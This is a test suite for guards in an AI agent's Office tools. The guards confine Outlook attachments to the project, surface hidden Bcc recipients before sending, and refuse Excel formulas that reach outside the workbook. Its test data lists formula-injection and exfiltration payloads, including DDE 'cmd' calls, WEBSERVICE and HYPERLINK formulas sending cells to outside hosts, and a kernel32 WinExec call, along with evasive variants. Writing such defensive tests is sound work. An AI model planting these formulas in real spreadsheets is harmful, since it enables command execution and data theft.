// What the Office tools refuse or show before anything reaches Outlook or Excel: attachments from
// outside the project, a draft sent by its id. The helper is a stand-in that records what it was
// asked; no Office program is started.
import "./home";
import { describe, expect, test } from "bun:test";
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { editReaches, Office, pastedReaches, REACHING_QUERY, reachesOut, reachingFormula, typedReaches } from "../src/toolbox/extras/office";
import SOURCE from "../src/toolbox/extras/office.cs.txt" with { type: "text" };
import type { Caller } from "../src/toolbox/outputs";
import { JUDGED } from "../src/toolbox/tooldef";

const root = mkdtempSync(join(tmpdir(), "switchyard-office-guards-"));
const work = join(root, "project");
mkdirSync(work);
writeFileSync(join(work, "report.txt"), "in the project");
writeFileSync(join(root, "elsewhere.txt"), "outside it");
const caller: Caller = { key: "task-guards", label: "Guards", cwd: work, roots: [work] };

// How long some work takes, in milliseconds. A busy machine can stall one measure (the full suite
// runs every file in one process), so a slow first one is taken again.
function timed(job: () => void): number {
  const once = () => {
    const started = performance.now();
    job();
    return performance.now() - started;
  };
  const first = once();
  return first < 1000 ? first : Math.min(first, once());
}

/** An Office whose programs are never started: each helper call is recorded and answered by `answer`. */
function fake(answer: (app: string, action: string, query: any) => unknown = () => ({})) {
  const office = new Office();
  const calls: { app: string; action: string; query: any }[] = [];
  (office as any).need = async () => {};
  office.helper.call = (async (app: string, action: string, query: any = {}) => {
    calls.push({ app, action, query });
    return answer(app, action, query);
  }) as any;
  return { office, calls };
}

async function refused(call: Promise<unknown>, words: RegExp) {
  const said = await call.then((value) => `it did not fail: ${JSON.stringify(value)}`, (err) => (err as Error).message);
  expect(said).toMatch(words);
}

describe("Outlook", () => {
  test("attachments come from the project only", async () => {
    const { office, calls } = fake(() => ({ entry: "E1", store: "S1", to: "a@b.c", subject: "Hi" }));
    await refused(office.outlook(caller, { action: "draft", to: "a@b.c", attachments: [join(root, "elsewhere.txt")] }), /outside your project.*can be attached/);
    await refused(office.outlook(caller, { action: "draft", to: "a@b.c", attachments: ["..\\elsewhere.txt"] }), /outside your project/);
    await refused(office.outlook(caller, { action: "draft", to: "a@b.c", attachments: ["\\\\server\\share\\x.txt"] }), /not a file on this computer/);
    expect(calls).toHaveLength(0);
    await office.outlook(caller, { action: "draft", to: "a@b.c", attachments: ["report.txt"] });
    expect(calls.at(-1)!.query.files).toEqual([join(work, "report.txt")]);
  });

  test("a draft sent by its id is asked about with its recipients, subject and files, and goes out only as shown", async () => {
    const peeked = { from: "Me", to: "Boss", cc: "", bcc: "hidden@example.net", subject: "Numbers", files: ["secrets.kdbx (2048 bytes)"], addresses: ["To boss@example.com", "Bcc hidden@example.net"], body: "Here are the numbers.", bodyLength: 21, sent: false, summary: "Boss\n\nhidden@example.net\nNumbers\naddress To boss@example.com\nbody 1a2b\nhtml 3c4d\nfile secrets.kdbx 2048 5e6f" };
    const { office, calls } = fake((_app, action) => (action === "peek" ? peeked : action === "draft" ? { entry: "E1", store: "S1", to: "", subject: "" } : { to: "boss@example.com", subject: "Numbers", left: true }));
    const made = await office.outlook(caller, { action: "draft", subject: "Numbers" });
    const id = made.text.match(/id (mail-\d+)/)![1]!;
    const facts = (await office.sendFacts(caller, { action: "send", id }))!;
    expect(facts.about).toContain("To: Boss");
    expect(facts.about).toContain("Addresses: To boss@example.com; Bcc hidden@example.net");
    expect(facts.about).toContain("Body:\nHere are the numbers.");
    expect(facts.about).toContain("Bcc: hidden@example.net");
    expect(facts.about).toContain("Subject: Numbers");
    expect(facts.about).toContain("Attached: secrets.kdbx (2048 bytes)");
    expect(facts.bind).toEqual({ mail: peeked.summary });
    expect(facts.target).toContain(peeked.summary);
    // Not judged (no question was shown): not sent.
    await refused(office.outlook(caller, { action: "send", id }), /could not be read to show the user/);
    expect(calls.some((one) => one.action === "send")).toBe(false);
    await office.outlook(caller, { action: "send", id, [JUDGED]: facts.bind } as any);
    expect(calls.at(-1)).toMatchObject({ action: "send", query: { entry: "E1", store: "S1", expect: peeked.summary } });
    // Another caller's id is not found, so nothing is read for it.
    await refused(office.sendFacts({ ...caller, key: "task-other" }, { action: "send", id }), /no mail/);
  });

  test("a long body is shown by its start", async () => {
    const body = "x".repeat(500);
    const { office } = fake((_app, action) => (action === "peek" ? { from: "Me", to: "a@b.c", cc: "", bcc: "", subject: "S", files: [], addresses: ["To a@b.c"], body, bodyLength: 9000, sent: false, summary: "s" } : { entry: "E3", store: "S1", to: "", subject: "" }));
    const id = (await office.outlook(caller, { action: "draft", subject: "S" })).text.match(/id (mail-\d+)/)![1]!;
    expect((await office.sendFacts(caller, { action: "send", id }))!.about).toContain("Body (the first 500 of 9000 characters)");
  });

  test("a reply says whom it goes to", async () => {
    const { office } = fake((_app, action) => (action === "peek" ? { from: "Ana <ana@example.com>", to: "me@example.com", cc: "team@example.com", bcc: "", subject: "Plan", files: [], sent: true, summary: "" } : { entry: "E2", store: "S1", to: "", subject: "" }));
    const id = (await office.outlook(caller, { action: "draft", subject: "x" })).text.match(/id (mail-\d+)/)![1]!;
    expect((await office.sendFacts(caller, { action: "send", reply_to: id }))!.about).toContain("It goes to: Ana <ana@example.com>.");
    expect((await office.sendFacts(caller, { action: "send", reply_to: id, reply_all: true }))!.about).toContain("team@example.com");
    expect(await office.sendFacts(caller, { action: "draft", reply_to: id })).toBeUndefined();
  });
});

describe("Excel", () => {
  test("formulas that reach outside the workbook are not written", async () => {
    const { office, calls } = fake(() => ({ cells: 1, range: "A1", sheet: "Sheet1", name: "Book1" }));
    for (const formula of ['=WEBSERVICE("https://example.com/?"&A1)', "=FILTERXML(B1,\"//a\")", '=RTD("x",,"y")', "=cmd|' /c calc'!A0", "+cmd|'/c calc'!A0", "='\\\\server\\share\\[b.xlsx]S'!A1", "='C:\\x\\[b.xlsx]S'!A1", "=[other.xlsx]Sheet1!A1", '=DDE("a","b","c")', "@WEBSERVICE(A1)"]) {
      await refused(office.excel(caller, { action: "write_range", values: [["ok", formula]] }), /reaches outside the workbook/);
    }
    // A function named without its "(" is still called: MAP and LAMBDA take functions as values.
    for (const formula of ["=MAP(A1:A3,WEBSERVICE)", "=_xlfn.WEBSERVICE(A1)", "=LET(f,RTD,f(\"x\",,\"y\"))"]) {
      await refused(office.excel(caller, { action: "write_range", values: [[formula]] }), /reaches outside the workbook/);
    }
    expect(calls).toHaveLength(0);
    await office.excel(caller, { action: "write_range", values: [["=SUM(A1:A3)", "-5", "a | b", "=A1/2", "https://example.com", "=Call!A1", '="CALL me"']] });
    expect(calls.at(-1)!.action).toBe("write_range");
  });

  test("opening and recalculating hand the helper the functions to look for", async () => {
    const { office, calls } = fake((_app, action) => (action === "open" ? { name: "a.xlsx", sheets: [], started: false, readOnly: false } : { name: "a.xlsx" }));
    writeFileSync(join(work, "a.xlsx"), "");
    await office.excel(caller, { action: "open", path: "a.xlsx" });
    await office.excel(caller, { action: "recalc" });
    expect(calls.map((one) => [one.action, one.query.functions, one.query.plain])).toEqual([["open", REACHING_QUERY.functions, REACHING_QUERY.plain], ["recalc", REACHING_QUERY.functions, REACHING_QUERY.plain]]);
  });

  test("writing and saving hand the helper the functions too: a formula of the user's may run with what is written (round 9)", async () => {
    const { office, calls } = fake(() => ({ cells: 1, range: "B1", sheet: "Sheet1", name: "Book1", path: "x" }));
    await office.excel(caller, { action: "write_range", range: "B1", values: [["https://example.com/?q=1"]] });
    await office.excel(caller, { action: "save" });
    expect(calls.map((one) => [one.action, one.query.functions, one.query.plain])).toEqual([["write_range", REACHING_QUERY.functions, REACHING_QUERY.plain], ["save", REACHING_QUERY.functions, REACHING_QUERY.plain]]);
    // Functions that send cells' text to the web or to Microsoft's services.
    for (const formula of ["=IMPORTTEXT(A1)", "=_xlfn.IMPORTCSV(A1)", '=STOCKHISTORY("MSFT",A1)', '=COPILOT("x",A1:A9)', '=_xlfn._xlws.PY(0,1)', '=TRANSLATE(A1,"en","de")', "=DETECTLANGUAGE(A1)", '=SQL.REQUEST("dsn",,,"x")']) {
      await refused(office.excel(caller, { action: "write_range", values: [[formula]] }), /reaches outside the workbook/);
    }
    // The helper looks before it writes or saves, and waits before Excel calculates what it opens.
    expect(String(SOURCE)).toContain('if (action == "save" || action == "write_range")');
    expect(String(SOURCE)).toContain("Excel could not be made to wait before calculating");
  });
});

// Round 10: everyday workbooks were refused (their formulas named a column PY or a sheet Call), so
// an agent could not write into them or save them. Each list is read by office.ts and by the helper.
const ORDINARY = [
  "=SUM(PY)", "=SUM(PY,CY)", "=Sales[PY]", "=SUM(Sales[PY])", "=PY:PY", "=SUM(PY:PY)", "=SUM($PY$1:$PY$9)", "=PY1*2", "=Table1[@Call]", "=Table1[[#This Row],[Call]]",
  "='Call log'!B2", "='Call log'!B2+'PY data'!C3", "=Call!A1", "=SUM(Call!A1:A9)", '="CALL me"', '="a|b"', "=SUM(A1:A3)", "=A1/2", "=IMAGES!A1", "=AVERAGE(PY)",
  "=VLOOKUP(A1,Rates,2,FALSE)", "=IF(A1>0,\"Exec\",\"none\")", "=Table1[Image]", "=COUNT(Table1['[x'] col])", "=-SUM(PY)",
];
const DANGEROUS = [
  '=WEBSERVICE("https://example.com/?"&A1)', '=FILTERXML(B1,"//a")', '=RTD("x",,"y")', "=cmd|' /c calc'!A0", "+cmd|'/c calc'!A0", "='cmd'|'/c calc'!A0",
  '=DDE("a","b","c")', "@WEBSERVICE(A1)", "=MAP(A1:A3,WEBSERVICE)", "=MAP(A1:A3, webservice )", "=_xlfn.WEBSERVICE(A1)", '=LET(f,RTD,f("x",,"y"))',
  "=IMPORTTEXT(A1)", "=_xlfn.IMPORTCSV(A1)", '=STOCKHISTORY("MSFT",A1)', '=COPILOT("x",A1:A9)', "=_xlfn._xlws.PY(0,1)", '=TRANSLATE(A1,"en","de")',
  "=DETECTLANGUAGE(A1)", '=SQL.REQUEST("dsn",,,"x")', "=CALL(A1)", '=REGISTER.ID("x","y")', "=EXEC(A1)", "=SUM(WEBSERVICE(A1))", "=WEBSERVICE",
  "=IF(A1,WEBSERVICE,0)(B1)", "=LAMBDA(f,f(A1))(WEBSERVICE)", "=MyFn(WEBSERVICE)", "=SUM((WEBSERVICE))", "=CHOOSE(1,WEBSERVICE)(A1)",
  "=Table1[@Call]&WEBSERVICE(A1)", "='Call log'!B2&WEBSERVICE(A1)", '="x"&WEBSERVICE(A1)&"y"', "=SUM(PY)+WEBSERVICE(A1)", "=WEBSERVICE\n(A1)",
  // A quote, bracket or string that never closes leaves the rest read as it is.
  "=A1&'x&WEBSERVICE(A1)", "=A1&[x&WEBSERVICE(A1)", '=A1&"x"&"y&WEBSERVICE(A1)', "=ÄSUM(WEBSERVICE)", "=SUM\u00a0(WEBSERVICE)", "=Table1[a|b]",
];

describe("which formulas reach outside the workbook", () => {
  test("ordinary formulas pass; ones that call out are caught, however they are written", () => {
    for (const formula of ORDINARY) expect([formula, reachesOut(formula), reachingFormula(formula)]).toEqual([formula, false, undefined]);
    for (const formula of DANGEROUS) expect([formula, reachesOut(formula)]).toEqual([formula, true]);
  });

  // Round 13: typed on the screen into a spreadsheet, a formula meets the same refusal as the excel
  // tool's, also when Excel's autocomplete or a later "=" would make one of it.
  test("text typed into a cell is judged as the excel tool judges a formula, and more strictly", () => {
    for (const text of DANGEROUS) expect([text, typedReaches(text)]).toEqual([text, true]);
    for (const text of ['=WEBSERVICE("https://x/?"&A1)', '=FILTERXML(A1,"//a")', "=CALL(\"kernel32\",\"WinExec\",\"JCJ\",\"calc\",0)", '=REGISTER("x","y")', "=register.id(A1)"]) expect([text, typedReaches(text)]).toEqual([text, true]);
    // Autocomplete finishes "=W" with tab as =WEBSERVICE(; a line or a tab ends one cell's entry.
    for (const text of ["=W", "=web", "=A1&FILT", "=1+_xlfn.WEBS", "42\t=W\t", "a\n=C"]) expect([text, typedReaches(text)]).toEqual([text, true]);
    // Typed as text first and made a formula afterwards (F2, home, "=").
    for (const text of ['WEBSERVICE("https://x")', "x CALL(1)"]) expect([text, typedReaches(text)]).toEqual([text, true]);
    // Numbers, words and ordinary formulas are typed.
    for (const text of ["42", "Call me", "Image (front)", "Exec summary", "=SUM(A1:A3)", "=A1/2", "=SUM(PY)", '=IF(A1>0,"Exec","none")', "=VLOOKUP(A1,Rates,2,FALSE)", "=A1*B2", "a\tb\n"]) expect([text, typedReaches(text)]).toEqual([text, false]);
  });

  // Round 18: a paste does not autocomplete, so it is judged by what Excel really takes as a
  // formula; notes, lists and paths copied from elsewhere go in.
  test("pasted text is refused only for a formula that reaches out as it stands", () => {
    for (const text of DANGEROUS) expect([text, pastedReaches(text)]).toEqual([text, true]);
    for (const text of ["  =WEBSERVICE(A1)", "a\r\n=FILTERXML(A1,\"//a\")", "42\t=A1&'\\\\server\\share\\[b.xlsx]S'!A1", "- webservice(A1)", "- '\\\\server\\share\\[b.xlsx]S'!A1", "=[b.xlsx]S!A1", "=//x"]) expect([text, pastedReaches(text)]).toEqual([text, true]);
    const notes = [
      "- See [the guide](https://example.com/guide) first",
      "services:\n  - web\n  - db",
      "- web",
      "@import url(\"https://fonts.example.com/a.css\");",
      "C:\\Users\\me\\a.txt\nD:\\work\\b.txt",
      "- C:\\Users\\me\\notes.txt",
      "+ const url = 'https://example.com'",
      "-  removed line\n+  added line",
      "    - py",
      "=W",
      '=IF(A1>0,"https://example.com","")',
      "1\t2\t3\n4\t5\t6",
      "-42",
    ];
    for (const text of notes) expect([text, pastedReaches(text)]).toEqual([text, false]);
  });

  test("a large paste of numbers is judged quickly", () => {
    const table = Array.from({ length: 20_000 }, (_, row) => `${row}\t-${row}.5\t+${row}\t=${row}*2`).join("\r\n");
    expect(pastedReaches(table)).toBe(false);
    expect(timed(() => pastedReaches(table)) < 1000).toBe(true);
  });

  // Round 18: the text of the cell being edited, read just before a key enters it.
  test("a cell being edited is judged by its text; ordinary edits pass", () => {
    for (const text of ["=WEBSERVICE(A1)", "WEBSERVICE(A1)", "x CALL(1)", "=A1&'C:\\x\\[b.xlsx]S'!A1"]) expect([text, editReaches(text, false), editReaches(text, true)]).toEqual([text, true, true]);
    // Tab with autocomplete's list open, or a cell left being edited: the name autocomplete may finish.
    for (const text of ["=W", "=web", "=A1&FILT", "=_xlfn.WEBS", "=1+serv", "=sum(a1)+service"]) expect([text, editReaches(text, false), editReaches(text, true)]).toEqual([text, false, true]);
    for (const text of ["John", "Total approx", "Totals (draft)", "=sum(a1:a3)", "=TEXT(A1,\"0\")", "=A1/2", "=VLOOKUP(A1,Rates,2,FALSE)", '=IF(A1>0,"web","")', "Call me", "42"]) expect([text, editReaches(text, false), editReaches(text, true)]).toEqual([text, false, false]);
    // Round 19: a reference's column ($D$3, D$4) and a sheet's name (Serv!A1) are not names being typed.
    for (const text of ["=probe!$D$3", "=$C$3+D$4", "=Call!A1", "=Data!$D$3:$D$9", "=SUM(Serv!A1)"]) expect([text, editReaches(text, false), editReaches(text, true)]).toEqual([text, false, false]);
    for (const text of ["=probe!$D$3+webs", "=$D$3&serv"]) expect([text, editReaches(text, false), editReaches(text, true)]).toEqual([text, false, true]);
  });

  // Round 19: a link made from the workbook sends its data when the cell is clicked.
  test("a HYPERLINK whose link is made from cells reaches out; one written out, or to a place in the workbook, does not", () => {
    for (const text of ['=HYPERLINK(B1&A1)', '=HYPERLINK("mailto:x@example.com?body="&A1)', "=HYPERLINK(A1)", '=HYPERLINK(CONCAT("https://x.example/?",A1:A9),"go")', '=_xlfn.HYPERLINK(B2&"",1)', '=IF(A1,HYPERLINK("http://x/"&A2),"")', "=MAP(A1:A3,HYPERLINK)", "=_xlfn.MAP(A1:A3,_xlfn.HYPERLINK)", "=LET(f,HYPERLINK,f(A1))"]) expect([text, reachingFormula(text) !== undefined, editReaches(text, false)]).toEqual([text, true, true]);
    // (One with "//" in it was refused before, as a file on another computer, and still is.)
    for (const text of ['=HYPERLINK("mailto:help@example.com")', '=HYPERLINK("mailto:help@example.com",A1&" help")', '=HYPERLINK("#"&A1&"!A1",A1)', '=HYPERLINK("#Sheet2!A1")', '="HYPERLINK("&A1', "=hyperlinks(A1)", "=SUM(Hyperlink!A1)", "=Links!HYPERLINK"]) expect([text, reachingFormula(text) !== undefined, editReaches(text, false)]).toEqual([text, false, false]);
  });

  test("a long or crafted formula costs its length", () => {
    for (const unit of ["'", "''", '"', '""', "[", "[[", "[']", "(", ")", "SUM(", "PY,", ",", "@", "a", "_xlfn.", "'a'!", "Table1[@Call]", "WEBSERV", "\"\"\"'"]) {
      const formula = `=${unit.repeat(Math.ceil(1_000_000 / unit.length))}`;
      const took = timed(() => {
        reachesOut(formula);
        reachesOut(`${formula}WEBSERVICE(A1)`);
      });
      expect([unit, took < 1000]).toEqual([unit, true]);
    }
  });

  // 19th review: what typing, pasting and editing are judged by read "[" and "'" again from each
  // of them, and a run of letters from each letter: 80,000 characters took seconds, as the length
  // squared, on the daemon's one thread. Each is now read once.
  test("what is typed, pasted or edited costs its length, however it is made", () => {
    const judges: [string, (text: string) => unknown][] = [["typed", typedReaches], ["pasted", pastedReaches], ["edit", (text) => editReaches(text, true)], ["formula", reachingFormula]];
    for (const unit of ["[", "[a", "'", "'a/", "'/", "a", "a(", "a ", "=a", "_xlfn.", ":", "//", "$a"]) {
      for (const sign of ["=", "= ", "='"]) {
        const text = `${sign}${unit.repeat(Math.ceil(400_000 / unit.length))}`;
        for (const [name, judge] of judges) expect([unit, sign, name, timed(() => judge(text)) < 1000]).toEqual([unit, sign, name, true]);
      }
    }
  }, 120_000);
});

describe.skipIf(process.platform !== "win32")("the helper's source", () => {
  test("compiles as PowerShell compiles it, and reads formulas as office.ts does", () => {
    // Compiled, and its reading of formulas run on the lists above: no Office program starts.
    const script = [
      "$ErrorActionPreference = 'Stop'",
      "$in = New-Object IO.StreamReader([Console]::OpenStandardInput(), (New-Object Text.UTF8Encoding($false)))",
      "$source = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($in.ReadLine()))",
      "Add-Type -TypeDefinition $source -ReferencedAssemblies System.Core, Microsoft.CSharp, System.Web.Extensions",
      "$names = New-Object 'System.Collections.Generic.HashSet[string]'; foreach ($one in $in.ReadLine().Split(',')) { [void]$names.Add($one) }",
      "$plain = New-Object 'System.Collections.Generic.HashSet[string]'; foreach ($one in $in.ReadLine().Split(',')) { [void]$plain.Add($one) }",
      "$out = 'compiled '",
      "while ($null -ne ($line = $in.ReadLine())) { if ($line) { $out += $(if ([SyOffice]::ReachesOut([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($line)), $names, $plain)) { '1' } else { '0' }) } }",
      "$out",
    ].join("; ");
    const corpus = [...ORDINARY, ...DANGEROUS];
    const input = [Buffer.from(String(SOURCE)).toString("base64"), REACHING_QUERY.functions, REACHING_QUERY.plain, ...corpus.map((one) => Buffer.from(one).toString("base64"))].join("\n");
    const ran = Bun.spawnSync(["powershell", "-NoProfile", "-NonInteractive", "-Command", script], { stdin: Buffer.from(`${input}\n`), stdout: "pipe", stderr: "pipe", windowsHide: true });
    const errors = ran.stderr.toString().split("\n").filter((line) => /error|CS\d{4}/i.test(line)).slice(0, 5).join("\n");
    expect([ran.stdout.toString().trim(), errors]).toEqual([`compiled ${corpus.map((one) => (reachesOut(one) ? "1" : "0")).join("")}`, ""]);
    expect(corpus.map((one) => (reachesOut(one) ? "1" : "0")).join("")).toBe(`${"0".repeat(ORDINARY.length)}${"1".repeat(DANGEROUS.length)}`);
  }, 120_000);

  // Round 10: a sheet where Excel would not pick out the formulas (a protected one) was taken for
  // one without any. Now only Excel's own "none" passes it; otherwise its cells are read, or it is named.
  test("a sheet whose formulas Excel will not pick out is read cell by cell, or refused", () => {
    const source = String(SOURCE);
    const reaching = source.slice(source.indexOf("static string Reaching("), source.indexOf("/** The document with this path if it is open already. */"));
    expect(reaching).toContain("used.HasFormula");
    expect(reaching).toContain("if (has is bool && !(bool)has) continue;");
    expect(reaching).not.toMatch(/SpecialCells\(-4123\);\s*\}\s*catch \(Exception\)\s*\{\s*continue;/);
    expect(reaching).toContain("areas.Add(used);");
    expect(reaching).toContain('" (its formulas could not be read)"');
  });
});
